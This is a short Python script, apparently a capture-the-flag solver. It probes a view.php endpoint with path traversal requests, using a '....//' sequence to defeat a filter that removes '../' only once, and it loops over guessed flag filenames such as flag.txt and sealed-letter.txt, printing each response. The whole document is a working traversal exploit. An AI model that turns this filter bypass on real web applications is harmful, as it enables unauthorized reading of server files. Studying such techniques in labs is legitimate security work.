import requests

BASE = "https://7304f4e29e8d.unit7000.site/view.php"
# single "../" strip  ->  "....//" collapses back to "../"  -> archive root
candidates = [
    "flag.txt", "letter.txt", "commander.txt", "commanders-letter.txt",
    "sealed-letter.txt", "sealed_letter.txt", "commanders-sealed-letter.txt",
    "secret.txt", "flag",
]
for name in candidates:
    doc = f"....//{name}"
    r = requests.get(BASE, params={"doc": doc})      # requests won't normalise "....//"
    print(f"[{r.status_code}] {doc:35} -> {r.text.strip()[:60]!r}")
